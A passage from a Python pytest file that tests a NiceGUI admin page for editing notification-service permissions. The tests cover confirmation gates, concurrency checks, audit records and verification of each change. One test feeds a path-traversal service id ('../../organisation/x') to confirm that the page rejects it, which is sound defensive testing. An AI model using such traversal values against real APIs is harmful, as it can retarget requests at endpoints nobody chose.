                "app.ui.pages.services.count_active_api_keys_by_service",
                new_callable=AsyncMock,
                return_value={},
            ),
            patch("app.ui.pages.services.count_sms_senders_by_service", new_callable=AsyncMock, return_value={}),
            patch("app.ui.pages.services.count_templates_by_service", new_callable=AsyncMock, return_value={}),
            patch("app.ui.pages.services.ui.table", return_value=mock_obj),
            patch("app.ui.pages.services.ui.row", return_value=mock_obj),
            patch("app.ui.pages.services.ui.button", return_value=mock_obj),
            patch("app.ui.pages.services.ui.space"),
            patch("app.ui.pages.services.add_copyable_slots"),
            patch("app.ui.pages.services.add_export_button", side_effect=lambda rows, *a, **k: captured.extend(rows)),
        ):
            await page_services.services_table.func(lambda: None)
    finally:
        _st.config = original
        _st.state = original_state
        _st.service_search_query = ""

    assert captured[0]["permissions"] == "email, sms, international_sms, letter, inbound_sms"


@pytest.mark.asyncio
async def test_services_table_renders_sms_sender_count(initialized_db, mock_config):
    """SMS Senders column follows Templates; values come from the per-(service, environment)
    count lookup, so the same service id in two environments gets distinct counts. Missing keys default to 0.
    """
    original = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.service_search_query = ""

    def make_row(service_id: str, environment: str = "development") -> SimpleNamespace:
        return SimpleNamespace(
            id=service_id,
            environment=environment,
            name=f"Service {service_id}",
            active=True,
            restricted=False,
            message_limit=1000,
            rate_limit=100,
            research_mode=False,
            count_as_live=True,
            permissions=json.dumps(["sms"]),
        )

    captured_rows: list = []
    captured_columns: list = []

    def capture_export(rows, columns, *args, **kwargs):
        captured_rows.extend(rows)
        captured_columns.extend(columns)

    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)
    mock_obj.add_slot = MagicMock(return_value=mock_obj)
    mock_obj.on = MagicMock(return_value=mock_obj)

    try:
        with (
            patch(
                "app.ui.pages.services.list_services",
                new_callable=AsyncMock,
                return_value=[make_row("svc-1"), make_row("svc-1", "production"), make_row("svc-2")],
            ),
            patch(
                "app.ui.pages.services.count_active_api_keys_by_service",
                new_callable=AsyncMock,
                return_value={},
            ),
            patch("app.ui.pages.services.count_templates_by_service", new_callable=AsyncMock, return_value={}),
            patch(
                "app.ui.pages.services.count_sms_senders_by_service",
                new_callable=AsyncMock,
                return_value={("svc-1", "development"): 3, ("svc-1", "production"): 5},
            ) as sms_counts,
            patch("app.ui.pages.services.ui.table", return_value=mock_obj),
            patch("app.ui.pages.services.ui.row", return_value=mock_obj),
            patch("app.ui.pages.services.ui.button", return_value=mock_obj),
            patch("app.ui.pages.services.ui.space"),
            patch("app.ui.pages.services.add_copyable_slots"),
            patch("app.ui.pages.services.add_export_button", side_effect=capture_export),
        ):
            await page_services.services_table.func(lambda: None)
    finally:
        _st.config = original
        _st.state = original_state
        _st.service_search_query = ""

    # SharedTestState defaults view_environments to [], so get_view_environment() returns None ("all").
    sms_counts.assert_awaited_once_with(None)
    names = [c["name"] for c in captured_columns]
    assert names.index("sms_senders") == names.index("templates") + 1
    sms_column = captured_columns[names.index("sms_senders")]
    assert sms_column == {"name": "sms_senders", "label": "SMS Senders", "field": "sms_senders"}
    by_key = {(r["id"], r["environment_value"]): r["sms_senders"] for r in captured_rows}
    assert by_key == {("svc-1", "development"): 3, ("svc-1", "production"): 5, ("svc-2", "development"): 0}


# ---------------------------------------------------------------------------
# Edit Service Permissions dialog
#
# Every closure in the dialog carries `# pragma: no cover`, so a green coverage
# number on app/ui/pages/services.py says nothing about whether these paths run.
# The harness below reaches them for real: it captures the callables that
# services_page wires to its widgets and invokes them, so the assertions pin
# behavior rather than statement execution.
# ---------------------------------------------------------------------------


class _ValueMock(MagicMock):
    """A MagicMock whose ``.value`` assignment behaves like a real NiceGUI element.

    ``nicegui/binding.py:146-155`` invokes the change handler inline, synchronously, and
    only when the new value actually differs. A plain MagicMock silently skips all of
    that, which hides exactly the re-entrancy bugs this dialog can have: closures that
    blank ``perms_challenge_input.value`` re-enter ``refresh_permission_ui`` through the
    change handler, and the "only on change" rule is the sole reason that terminates.
    """

    @property
    def value(self):
        return self.__dict__.get("_value")

    @value.setter
    def value(self, new):
        old = self.__dict__.get("_value")
        self.__dict__["_value"] = new
        if old == new:
            return
        for handler in self.__dict__.get("_change_handlers", []):
            handler(SimpleNamespace(value=new, sender=self))


class _WidgetProbe:
    """Recording stand-ins for the NiceGUI elements services_page builds."""

    def __init__(self):
        self.widgets: dict = {}
        self.events: dict = {}

    def factory(self, kind):
        def make(*args, **kwargs):
            m = _ValueMock()
            m.__dict__["_change_handlers"] = []
            m.__enter__ = Mock(return_value=m)
            m.__exit__ = Mock(return_value=False)
            m.classes = MagicMock(return_value=m)
            m.props = MagicMock(return_value=m)
            m.style = MagicMock(return_value=m)
            m.add_slot = MagicMock(return_value=m)
            m.on_click = MagicMock(return_value=m)
            m.value = kwargs.get("value")
            m.text = ""
            m.init_args = args
            m.init_kwargs = kwargs

            def _on_value_change(handler):
                m.__dict__["_change_handlers"].append(handler)
                return m

            def _on(event, handler=None, *a, **k):
                if handler is not None:
                    self.events.setdefault(event, []).append(handler)
                    # Also recorded per-widget: two dialogs now listen for "hide" and
                    # they must do different things, so a flat by-event list cannot say
                    # which handler belongs to which.
                    m.__dict__.setdefault("_event_handlers", {}).setdefault(event, []).append(handler)
                return m

            m.on_value_change = MagicMock(side_effect=_on_value_change)
            m.on = MagicMock(side_effect=_on)
            self.widgets.setdefault(kind, []).append(m)
            return m

        return make

    def of_kind(self, kind):
        return self.widgets.get(kind, [])

    def first_arg_labels(self, kind):
        return [w.init_args[0] if w.init_args else None for w in self.of_kind(kind)]

    def all_starting_with(self, kind, prefix):
        return [
            w
            for w in self.of_kind(kind)
            if w.init_args and isinstance(w.init_args[0], str) and w.init_args[0].startswith(prefix)
        ]

    def widget_starting_with(self, kind, prefix):
        found = self.all_starting_with(kind, prefix)
        if not found:
            raise AssertionError(f"no {kind} whose label starts with {prefix!r}; had {self.first_arg_labels(kind)}")
        return found[0]

    def change_handler(self, kind, prefix):
        widget = self.widget_starting_with(kind, prefix)
        assert widget.on_value_change.call_args is not None, f"{prefix!r} has no change handler"
        return widget.on_value_change.call_args.args[0]


@contextmanager
def _permissions_probe():
    """services_page under recording widgets. Yields the probe plus the ui.notify mock."""
    from contextlib import ExitStack

    probe = _WidgetProbe()
    kinds = (
        "label",
        "button",
        "checkbox",
        "input",
        "number",
        "column",
        "card",
        "row",
        "dialog",
        "separator",
        "space",
    )
    with mock_page_ui("app.ui.pages.services"), ExitStack() as stack:
        for kind in kinds:
            stack.enter_context(patch(f"app.ui.pages.services.ui.{kind}", side_effect=probe.factory(kind)))
        probe.notify = stack.enter_context(patch("app.ui.pages.services.ui.notify"))
        yield probe


def _notify_texts(notify_mock):
    return [c.args[0] if c.args else "" for c in notify_mock.call_args_list]


def _handlers_for(widget, event):
    return widget.__dict__.get("_event_handlers", {}).get(event, [])


def _pending_permission_change(dialog):
    """The dialog's stash of the approved diff.

    It is a closure local, reached here through the bound ``dict.clear`` the page
    registers as the final dialog's hide handler. Deliberately not exposed by production
    code just for tests.
    """
    return _handlers_for(dialog.final_dialog, "hide")[0].__self__


async def _build_permissions_dialog(probe, *, api, protected=False, service=None, base_url="https://dev-notify.va.gov"):
    """Run services_page and return the wired-up pieces of the permissions dialog."""
    svc = service or {
        "id": "svc-1",
        "environment_value": "development",
        "name": "VEText",
        "_row_key": "svc-1|development",
    }
    with (
        patch.object(page_services, "services_table", new_callable=AsyncMock) as table,
        patch("app.ui.pages.services.ensure_admin_auth", new_callable=AsyncMock, return_value=True),
        patch("app.ui.pages.services.build_api_client", new_callable=AsyncMock, return_value=api),
        patch("app.ui.pages.services.is_env_protected", new_callable=AsyncMock, return_value=protected),
        patch("app.ui.pages.services.get_raw_base_url", new_callable=AsyncMock, return_value=base_url),
        patch(
            "app.ui.pages.services.write_permission_audit",
            return_value="data/permission_changes/permission_change_x.json",
        ) as write_audit,
        patch("app.ui.pages.services.rewrite_json_artifact") as rewrite_audit,
        patch("app.ui.pages.services.update_service_permissions_cache", new_callable=AsyncMock) as cache_write,
    ):
        await page_services.services_page()
        selected_service = table.call_args.args[1]
        open_handler = table.call_args.args[3]
        selected_service.update(svc)
        yield SimpleNamespace(
            table=table,
            selected_service=selected_service,
            open_dialog=open_handler,
            submit=probe.widget_starting_with("button", "No changes").on_click.call_args.args[0],
            execute=probe.widget_starting_with("button", "Execute Change").on_click.call_args.args[0],
            perms_dialog=probe.of_kind("dialog")[1],
            final_dialog=probe.of_kind("dialog")[2],
            submit_button=probe.widget_starting_with("button", "No changes"),
            cancel=probe.all_starting_with("button", "Cancel")[0].on_click.call_args.args[0],
            final_cancel=probe.all_starting_with("button", "Cancel")[1].on_click.call_args.args[0],
            challenge_input=probe.of_kind("input")[0],
            write_audit=write_audit,
            rewrite_audit=rewrite_audit,
            cache_write=cache_write,
        )


@contextmanager
def _services_state(mock_config):
    original, original_state = _st.config, _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.service_search_query = ""
    try:
        yield
    finally:
        _st.config = original
        _st.state = original_state
        _st.service_search_query = ""


def _service_body(permissions, service_id="svc-1", name="VEText"):
    return {"id": service_id, "name": name, "permissions": permissions}


@pytest.mark.asyncio
async def test_services_table_permissions_button_is_conditional(initialized_db, mock_config):
    """The Edit Permissions button appears only when services_table is given a handler.

    services_table is also reached with on_permissions_click=None from any caller that
    renders a read-only table, and a destructive button leaking into that view is the
    failure this pins.
    """
    with _services_state(mock_config):
        probe = _WidgetProbe()
        on_permissions = lambda: None  # noqa: E731

        async def render(**kwargs):
            probe.widgets.clear()
            with (
                patch("app.ui.pages.services.list_services", new_callable=AsyncMock, return_value=[]),
                patch(
                    "app.ui.pages.services.count_active_api_keys_by_service",
                    new_callable=AsyncMock,
                    return_value={},
                ),
                patch("app.ui.pages.services.count_sms_senders_by_service", new_callable=AsyncMock, return_value={}),
                patch("app.ui.pages.services.count_templates_by_service", new_callable=AsyncMock, return_value={}),
                patch("app.ui.pages.services.ui.table", side_effect=probe.factory("table")),
                patch("app.ui.pages.services.ui.row", side_effect=probe.factory("row")),
                patch("app.ui.pages.services.ui.button", side_effect=probe.factory("button")),
                patch("app.ui.pages.services.ui.space"),
                patch("app.ui.pages.services.add_copyable_slots"),
                patch("app.ui.pages.services.add_export_button"),
            ):
                await page_services.services_table.func(lambda: None, **kwargs)

        await render()
        assert "Edit Permissions" not in probe.first_arg_labels("button")

        await render(on_permissions_click=on_permissions)
        assert "Edit Permissions" in probe.first_arg_labels("button")
        button = probe.widget_starting_with("button", "Edit Permissions")
        assert button.init_kwargs["on_click"] is on_permissions
        assert button.init_kwargs["color"] == "warning"


@pytest.mark.asyncio
async def test_services_page_passes_permissions_handler_to_table(initialized_db, mock_config):
    """services_page must hand its own open-dialog closure to services_table."""
    with _services_state(mock_config), _permissions_probe():
        with patch.object(page_services, "services_table", new_callable=AsyncMock) as table:
            await page_services.services_page()
        handler = table.call_args.args[3]
        assert handler.__name__ == "handle_open_permissions_dialog"


@pytest.mark.asyncio
async def test_permissions_dialog_requires_a_selected_service(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        async for dialog in _build_permissions_dialog(probe, api=api):
            dialog.selected_service.clear()
            await dialog.open_dialog()
        assert "Select a service from the table first" in _notify_texts(probe.notify)
        api.get_service.assert_not_called()


@pytest.mark.asyncio
async def test_permissions_dialog_reports_malformed_permissions_instead_of_doing_nothing(initialized_db, mock_config):
    """A str permissions value must surface an error, not a silent no-op.

    normalize_permissions raises TypeError on a str rather than returning ['e','m',...].
    nicegui.events.handle_event swallows that exception into app.handle_exception, and
    this app registers no exception handler, so an unguarded call would leave the
    operator clicking a button that does nothing.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body("email,sms")
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
        texts = _notify_texts(probe.notify)
        assert any("malformed permissions value" in t and "got str" in t for t in texts), texts
        dialog.perms_dialog.open.assert_not_called()


@pytest.mark.asyncio
async def test_permissions_dialog_stops_when_api_returns_a_different_service(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email"], service_id="other-svc")
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
        assert any("returned service other-svc" in t for t in _notify_texts(probe.notify))
        dialog.perms_dialog.open.assert_not_called()


@pytest.mark.asyncio
async def test_permissions_dialog_stops_when_the_response_has_no_permissions_key(initialized_db, mock_config):
    """A missing key is not an empty set, and conflating them is a silent full wipe.

    The trace: a production service holds ["email", "sms", "international_sms"], the
    response carries the right id but no "permissions" key, `.get()` yields None,
    normalize_permissions(None) yields [], every box renders unticked. Ticking `email`
    then computes removed=() -- tier ELEVATED, so no typed challenge, no acknowledgements,
    no final dialog -- and the replace-everything POST destroys the other two. The verify
    read agrees, because the service really does hold only `email` by then, so the
    operator is shown a green success and the audit's `before` (the rollback value) is [].
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = {"id": "svc-1", "name": "VEText"}
        async for dialog in _build_permissions_dialog(probe, api=api, protected=True):
            await dialog.open_dialog()
        texts = _notify_texts(probe.notify)
        assert any("no 'permissions' key" in t for t in texts), texts
        dialog.perms_dialog.open.assert_not_called()
        assert not probe.of_kind("checkbox"), "no editor may be built from an unknown permission set"


@pytest.mark.asyncio
async def test_permissions_dialog_stops_on_a_non_string_permission_element(initialized_db, mock_config):
    """Strict normalization on the read path: a bad element must stop, not be filtered.

    Filtering is fail-open in the worst direction. ["email", "sms", 0] silently becomes
    ("email", "sms"), so the 0 appears in no diff entry, earns no acknowledgement, and is
    destroyed by the POST with LESS friction than a change the operator can see.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email", "sms", 0])
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
        texts = _notify_texts(probe.notify)
        assert any("malformed permissions value" in t and "not str" in t for t in texts), texts
        dialog.perms_dialog.open.assert_not_called()


@pytest.mark.asyncio
async def test_permissions_dialog_refuses_a_service_id_that_is_not_a_url_path_segment(initialized_db, mock_config):
    """The id comes from the sync cache, i.e. from the API, and lands in the request URL.

    httpx resolves dot segments against the base URL, so this would not 404 -- it would
    retarget the POST at an endpoint nobody chose.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        svc = {
            "id": "../../organisation/x",
            "environment_value": "development",
            "name": "VEText",
            "_row_key": "x|development",
        }
        async for dialog in _build_permissions_dialog(probe, api=api, service=svc):
            await dialog.open_dialog()
        assert any("not a safe URL path segment" in t for t in _notify_texts(probe.notify))
        api.get_service.assert_not_called()


@pytest.mark.asyncio
async def test_permissions_concurrency_reread_refuses_an_unparseable_body(initialized_db, mock_config):
    """get_service returns {} for a non-dict body, which used to read as "no permissions".

    With an empty diff.before that made the staleness gate pass on a garbage response.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [_service_body([]), {}]
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()

        api.update_service_permissions.assert_not_awaited()
        dialog.write_audit.assert_not_called()
        assert any("Unusable response re-reading" in t for t in _notify_texts(probe.notify))


@pytest.mark.asyncio
async def test_permissions_verification_refuses_an_unparseable_body_when_clearing_everything(
    initialized_db, mock_config
):
    """The false-success case: an unparseable verify read while clearing all permissions.

    get_service returns {} for a non-dict body, so verified was []; clearing everything
    makes diff.after () as well, and permissions_equal([], ()) is True. The most
    destructive operation this tool performs was reported "updated and verified" and
    recorded outcome "success" on a response nobody could parse -- and that same [] was
    written into the local permissions cache.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [_service_body(["email"]), _service_body(["email"]), {}]
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "Email notifications")(SimpleNamespace(value=False))
            await dialog.submit()

        api.update_service_permissions.assert_awaited_once_with("svc-1", [])
        texts = _notify_texts(probe.notify)
        assert not any("updated and verified" in t for t in texts), texts
        assert any("verification response is unusable" in t for t in texts), texts
        assert dialog.rewrite_audit.call_args.args[1]["outcome"] == "error"
        dialog.cache_write.assert_not_awaited()


@pytest.mark.asyncio
async def test_permissions_dialog_offers_every_known_permission_plus_unknown_live_values(initialized_db, mock_config):
    """The union matters: a live value missing from the checkbox list would be deleted."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email", "letter"])
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
        labels = probe.first_arg_labels("checkbox")
        assert "Email notifications" in labels
        assert "Scheduled notifications  (currently unsupported by the API)" in labels
        assert "letter  (unrecognized -- not documented by the API)" in labels
        assert probe.widget_starting_with("checkbox", "letter").init_kwargs["value"] is True
        assert probe.widget_starting_with("checkbox", "SMS notifications").init_kwargs["value"] is False
        dialog.perms_dialog.open.assert_called_once()


@pytest.mark.asyncio
async def test_permissions_additive_change_sends_full_replacement_set(initialized_db, mock_config):
    """The request body is the whole intended set, not just the delta."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            _service_body(["email", "sms"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            # T1: not protected, additive only. The submit button must NOT be red -- if it
            # is red here it is red everywhere, and a production removal looks identical.
            assert dialog.submit_button.props.call_args.args[0] == "color=primary"
            await dialog.submit()

        api.update_service_permissions.assert_awaited_once_with("svc-1", ["email", "sms"])
        # The rollback record is written before the request, with the pre-change set.
        attempted = dialog.write_audit.call_args.args[0]
        assert attempted["outcome"] == "attempted"
        assert attempted["before"] == ["email"]
        assert attempted["after"] == ["email", "sms"]
        final = dialog.rewrite_audit.call_args.args[1]
        assert final["outcome"] == "success"
        assert final["verified"] == ["email", "sms"]
        dialog.cache_write.assert_awaited_once_with(
            service_id="svc-1", permissions=["email", "sms"], environment="development"
        )
        # A non-production addition must not require the final dialog.
        dialog.final_dialog.open.assert_not_called()


@pytest.mark.asyncio
async def test_permissions_change_aborts_when_service_changed_since_dialog_opened(initialized_db, mock_config):
    """Concurrency re-check: nothing is sent and no audit record is created."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email", "push"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()

        api.update_service_permissions.assert_not_awaited()
        dialog.write_audit.assert_not_called()
        assert any("changed since this dialog was opened" in t for t in _notify_texts(probe.notify))


@pytest.mark.asyncio
async def test_permissions_verification_mismatch_is_recorded_and_reported(initialized_db, mock_config):
    """A 2xx is not proof. The verify read decides the recorded outcome."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            _service_body(["email"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()

        api.update_service_permissions.assert_awaited_once()
        final = dialog.rewrite_audit.call_args.args[1]
        assert final["outcome"] == "mismatch"
        assert final["verified"] == ["email"]
        assert any("VERIFICATION MISMATCH" in t for t in _notify_texts(probe.notify))


@pytest.mark.asyncio
async def test_permissions_http_error_records_error_outcome_and_leaves_rollback_value(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [_service_body(["email"]), _service_body(["email"])]
        api.update_service_permissions.side_effect = httpx.HTTPStatusError(
            "boom",
            request=httpx.Request("POST", "https://example.test/service/svc-1"),
            response=httpx.Response(500, json={"message": "internal"}),
        )
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            await dialog.submit()

        assert any("Do NOT retry" in t for t in _notify_texts(probe.notify))
        final = dialog.rewrite_audit.call_args.args[1]
        assert final["outcome"] == "error"
        assert final["before"] == ["email"]
        dialog.cache_write.assert_not_awaited()


@pytest.mark.asyncio
async def test_production_removal_is_gated_by_typed_name_and_acknowledgements(initialized_db, mock_config):
    """The CRITICAL tier must block submit until both halves of the challenge are done."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email", "sms"]),
            _service_body(["email", "sms"]),
            _service_body(["email"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api, protected=True):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=False))

            # An acknowledgement checkbox was raised for the removed value.
            ack = probe.widget_starting_with("checkbox", "I confirm removing 'sms'")

            # Neither half done: submit refuses and the final dialog stays shut.
            await dialog.submit()
            assert "Complete the confirmation before continuing" in _notify_texts(probe.notify)
            dialog.final_dialog.open.assert_not_called()

            # Typed name alone is not enough.
            dialog.challenge_input.value = "VEText"
            await dialog.submit()
            dialog.final_dialog.open.assert_not_called()

            # Both halves done: the final dialog opens, and only then does anything send.
            ack.value = True
            await dialog.submit()
            dialog.final_dialog.open.assert_called_once()
            api.update_service_permissions.assert_not_awaited()

            await dialog.execute()

        api.update_service_permissions.assert_awaited_once_with("svc-1", ["email"])
        assert dialog.write_audit.call_args.args[0]["protected"] is True
        assert dialog.rewrite_audit.call_args.args[1]["outcome"] == "success"


@pytest.mark.asyncio
async def test_permissions_final_execute_without_an_approved_diff_sends_nothing(initialized_db, mock_config):
    """Execute must never fall back to recomputing the diff it was meant to replay."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.execute()
        assert "The approved change was lost. Reopen the dialog." in _notify_texts(probe.notify)
        api.update_service_permissions.assert_not_awaited()


@pytest.mark.asyncio
async def test_dismissing_the_permissions_dialog_clears_state(initialized_db, mock_config):
    """ESC and backdrop dismissal never reach Cancel, so the hide listener must clear."""
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email"])
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            handlers = _handlers_for(dialog.perms_dialog, "hide")
            assert len(handlers) == 1, "the permissions dialog must listen for hide"
            handlers[0]()
            # Context is gone, so a subsequent submit cannot send anything.
            await dialog.submit()
        assert "No permission changes selected" in _notify_texts(probe.notify)
        api.update_service_permissions.assert_not_awaited()


@pytest.mark.asyncio
async def test_cancelling_the_final_dialog_leaves_the_outer_dialog_state_intact(initialized_db, mock_config):
    """Dismissing the final dialog drops the approved diff and nothing else.

    The outer dialog's state must survive: if backing out of the last confirmation also
    cleared it, the operator would silently lose their checkbox selections and typed
    challenge. The approval itself must NOT survive -- an approval that outlives the
    dialog which displayed it is a diff that can be executed without being re-shown --
    but re-approving is one click, because the outer state is still there.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email", "sms"]),
            _service_body(["email", "sms"]),
            _service_body(["email"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api, protected=True):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=False))
            dialog.challenge_input.value = "VEText"
            probe.widget_starting_with("checkbox", "I confirm removing 'sms'").value = True
            await dialog.submit()
            dialog.final_dialog.open.assert_called_once()

            # The final dialog's Cancel is wired straight to its own close, nothing else.
            assert dialog.final_cancel is dialog.final_dialog.close
            dialog.final_cancel()
            # close() only pushes a prop update; Quasar's "hide" round-trips separately.
            final_hide = _handlers_for(dialog.final_dialog, "hide")
            assert len(final_hide) == 1, "the final dialog must listen for hide"
            final_hide[0]()

            # The approval is gone.
            await dialog.execute()
            assert "The approved change was lost. Reopen the dialog." in _notify_texts(probe.notify)
            api.update_service_permissions.assert_not_awaited()

            # But the operator's work is not: one click re-approves and re-opens.
            await dialog.submit()
            assert dialog.final_dialog.open.call_count == 2
            await dialog.execute()

        api.update_service_permissions.assert_awaited_once_with("svc-1", ["email"])


@pytest.mark.asyncio
async def test_execute_refuses_a_stashed_diff_that_no_longer_passes_the_gate(initialized_db, mock_config):
    """The last click before a production wipe re-derives the tier and re-tests the gate.

    Safe today only because the final dialog has one opener and the stash is written only
    after the gate passed. This pins that a tampered or stale stash cannot be executed.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        from app.ui.permission_helpers import diff_permissions

        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email", "sms"]),
            _service_body(["email", "sms"]),
            _service_body(["email"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api, protected=True):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=False))
            dialog.challenge_input.value = "VEText"
            probe.widget_starting_with("checkbox", "I confirm removing 'sms'").value = True
            await dialog.submit()
            dialog.final_dialog.open.assert_called_once()

            # Swap the approved diff for a wider one the operator never acknowledged.
            _pending_permission_change(dialog)["diff"] = diff_permissions(["email", "sms"], [])

            await dialog.execute()

        api.update_service_permissions.assert_not_awaited()
        assert any("no longer passes its confirmation gate" in t for t in _notify_texts(probe.notify))


@pytest.mark.asyncio
async def test_a_second_click_while_a_change_is_in_flight_is_refused(initialized_db, mock_config):
    """disable() is a client round-trip, so two fast clicks both dispatch.

    Without a synchronous in-flight flag that is two concurrent POSTs and two audit files.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.side_effect = [
            _service_body(["email"]),
            _service_body(["email"]),
            _service_body(["email", "sms"]),
        ]
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))

            second: list = []

            async def reenter(*_a, **_k):
                # Lands while the first run is suspended, exactly as a second websocket
                # click event would.
                second.append(await dialog.submit())

            api.update_service_permissions.side_effect = reenter
            await dialog.submit()

        api.update_service_permissions.assert_awaited_once()
        assert dialog.write_audit.call_count == 1, "a second run would write a second audit file"
        assert "A permission change is already in progress." in _notify_texts(probe.notify)


@pytest.mark.asyncio
async def test_permissions_cancel_clears_state_and_closes(initialized_db, mock_config):
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email"])
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            probe.change_handler("checkbox", "SMS notifications")(SimpleNamespace(value=True))
            dialog.cancel()
            dialog.perms_dialog.close.assert_called_once()
            await dialog.submit()
        assert "No permission changes selected" in _notify_texts(probe.notify)
        api.update_service_permissions.assert_not_awaited()


@pytest.mark.asyncio
async def test_challenge_input_change_after_state_is_cleared_does_not_raise(initialized_db, mock_config):
    """clear_permission_state() assigns perms_challenge_input.value = "" last.

    On a real ui.input that assignment fires the change handler synchronously (verified
    against nicegui 1.4.37: BindableProperty.__set__ invokes _handle_value_change inline,
    and only when the value actually differs). The handler then runs refresh_permission_ui
    against a permission_context that was cleared two lines earlier, so every lookup must
    tolerate a missing key.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email"])
        async for dialog in _build_permissions_dialog(probe, api=api):
            await dialog.open_dialog()
            on_challenge_change = dialog.challenge_input.on_value_change.call_args.args[0]
            _handlers_for(dialog.perms_dialog, "hide")[0]()
            on_challenge_change(SimpleNamespace(value=""))
            # And again with the dialog never having been opened at all.
            _handlers_for(dialog.perms_dialog, "hide")[0]()
            on_challenge_change(SimpleNamespace(value="anything"))


def _submit_is_enabled(button):
    """Whether the most recent enable/disable call on the submit button was enable."""
    calls = [c for c in button.mock_calls if c[0] in ("enable", "disable")]
    assert calls, "refresh_permission_ui must always settle the submit button"
    return calls[-1][0] == "enable"


@pytest.mark.asyncio
async def test_leaving_critical_disarms_both_halves_of_the_challenge(initialized_db, mock_config):
    """Toggling out of and back into CRITICAL must re-arm the gate from scratch.

    The erosion this pins: untick a production permission (CRITICAL, acknowledgement box
    appears), satisfy both halves, re-tick the permission so the tier drops to NONE, then
    untick it again. Because the tier drop stops calling rebuild_acknowledgements,
    `acknowledged_for` was left holding the old removed-tuple and the rebuild
    short-circuited on re-entry -- leaving the old acknowledgement ticked. The typed name
    was never cleared either, so both halves of the CRITICAL gate could be found already
    satisfied after a two-click round trip.

    This also exercises the re-entrancy: blanking the challenge input fires its change
    handler, which re-enters refresh_permission_ui, which calls disarm_challenge again.
    It terminates only because a value assignment that does not change the value fires
    nothing (nicegui/binding.py:146-155, mirrored by _ValueMock). A RecursionError here
    is the failure mode.
    """
    with _services_state(mock_config), _permissions_probe() as probe:
        api = AsyncMock()
        api.get_service.return_value = _service_body(["email", "sms"])
        async for dialog in _build_permissions_dialog(probe, api=api, protected=True):
            await dialog.open_dialog()
            sms = probe.widget_starting_with("checkbox", "SMS notifications")

            # Enter CRITICAL and satisfy both halves.
            sms.value = False
